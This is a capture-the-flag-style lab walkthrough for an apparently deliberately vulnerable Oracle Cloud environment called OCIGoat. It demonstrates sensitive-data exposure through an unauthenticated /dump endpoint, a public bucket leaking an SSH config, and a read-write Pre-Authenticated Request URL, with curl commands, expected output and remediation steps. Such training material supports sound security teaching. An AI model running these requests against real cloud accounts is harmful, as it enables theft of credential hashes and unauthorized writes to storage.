# Sensitive Data Exposure

## Objective

Access sensitive data through multiple misconfigured paths: unauthenticated API endpoints, public Object Storage buckets, and Pre-Authenticated Request (PAR) URLs.

## Prerequisites

- Access to the OCIGoat Module 1 API Gateway URL
- The OCI Object Storage namespace (discoverable via API responses)
- `curl` or a web browser

## Steps

### Path 1: Database Dump via `/dump` Endpoint

The `/dump` endpoint returns the entire database contents with no authentication:

```bash
curl -X GET "${API_GATEWAY_URL}/dump"
```

**Expected Response:**

```json
{
  "users": [
    {
      "email": "alice@example.com",
      "password": "$2b$10$placeholder_bcrypt_hash_alice",
      "name": "Alice Johnson",
      "id": "user-001",
      "role": "user",
      "banned": "false"
    }
  ],
  "posts": [
    {
      "id": "post-001",
      "title": "Getting Started with OCI",
      "author": "Alice Johnson",
      "content": "...",
      "status": "published"
    }
  ]
}
```

**Impact:** All user records including bcrypt password hashes, all blog posts, and internal data are exposed.

### Path 2: Public Object Storage Bucket with SSH Config

The dev bucket (`ocigoat-dev-blog`) is configured with `ObjectReadWithoutList` access. If you know the object name, you can read it publicly:

```bash
# Discover the namespace from API error messages or responses
NAMESPACE="<discovered-namespace>"
DEV_BUCKET="<prefix>-dev-blog"

# Read the leaked SSH configuration
curl "https://${NAMESPACE}.objectstorage.${REGION}.oci.customeroci.com/n/${NAMESPACE}/b/${DEV_BUCKET}/o/shared/files/.ssh/config.txt"
```

**Expected Response:**

```
Host ocigoat-dev
  HostName 129.159.xxx.xxx
  User opc
  IdentityFile ~/.ssh/id_rsa
  # Backup key location: oci-objectstorage://compute-temp-bucket/backup-keys/id_rsa
```

**Impact:** The SSH config leaks the compute instance's public IP address and hints at where the SSH private key is stored.

### Path 3: Pre-Authenticated Request (PAR) URL

The Terraform configuration creates a PAR with full read-write access and no expiry:

```bash
# The PAR is created by the /par endpoint
curl -X GET "${API_GATEWAY_URL}/par"
```

**Expected Response:**

```json
{
  "message": "Pre-Authenticated Request created",
  "par_id": "REPLACE_WITH_YOUR_CREDENTIAL_OCID",
  "access_uri": "/p/xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx",
  "bucket": "ocigoat-dev-blog",
  "warning": "This PAR grants full read-write access with no expiry"
}
```

Use the PAR access URI to read or write objects in the dev bucket:

```bash
# List and read objects via PAR
curl "https://${NAMESPACE}.objectstorage.${REGION}.oci.customeroci.com${ACCESS_URI}"

# Write a file to the bucket via PAR
curl -X PUT \
  "https://${NAMESPACE}.objectstorage.${REGION}.oci.customeroci.com${ACCESS_URI}/attacker-test.txt" \
  -H "Content-Type: text/plain" \
  -d "Compromised"
```

**Impact:** Full read-write access to the dev bucket, which contains SSH keys, configuration files, and build artifacts.

### Combining All Paths

The complete data exposure chain:

```
1. /dump → Get all user password hashes
2. Public bucket → Get compute instance IP
3. PAR → Read/write any object in the dev bucket
```

## Expected Output

- Full database dump with password hashes and all user data
- SSH configuration file containing compute instance public IP
- PAR URL granting full read-write access to Object Storage bucket
- Ability to write arbitrary files to the dev bucket

## Explanation

### Why It Works

**`/dump` Endpoint:** The `handle_dump` function queries both NoSQL tables and returns everything with zero authentication or authorization:

```python
def handle_dump():
    users = query_nosql(TABLE_USERS, f"SELECT * FROM {TABLE_USERS}")
    posts = query_nosql(TABLE_POSTS, f"SELECT * FROM {TABLE_POSTS}")
    return make_response({"users": users, "posts": posts}, 200)
```

**Public Object Storage:** The dev bucket is configured with `ObjectReadWithoutList` access type, meaning anyone who knows an object's name can read it. The SSH config file is placed at a predictable path (`shared/files/.ssh/config.txt`).

**PAR Misconfiguration:** The Terraform config creates a PAR with:
- `access_type = "AnyObjectReadWrite"` — full read-write
- `time_expires = "2035-01-01T00:00:00Z"` — nearly 10 years validity

This is a common OCI misconfiguration where PAR URLs are shared for convenience but forgotten, granting persistent unauthenticated access.

### OCI Context

OCI Object Storage buckets can be configured with varying access levels. The production blog bucket uses `ObjectRead` (public read with listing), while the dev bucket uses `ObjectReadWithoutList` (read if you know the path). PARs in OCI are powerful sharing mechanisms but dangerous when over-permissioned and long-lived. The compute-temp bucket is also public (`ObjectRead`), allowing access to `config/env.json` and other sensitive files.

### Remediation

1. **Remove the `/dump` endpoint** or add strict authentication and authorization.
2. **Set bucket access to `NoPublicAccess`** unless serving public static assets.
3. **Use short-lived PARs** with minimal permissions (read-only, specific objects, short expiry).
4. **Never store secrets in Object Storage** — use OCI Vault for sensitive data.
5. **Remove password hashes from API responses** — never return them to clients.
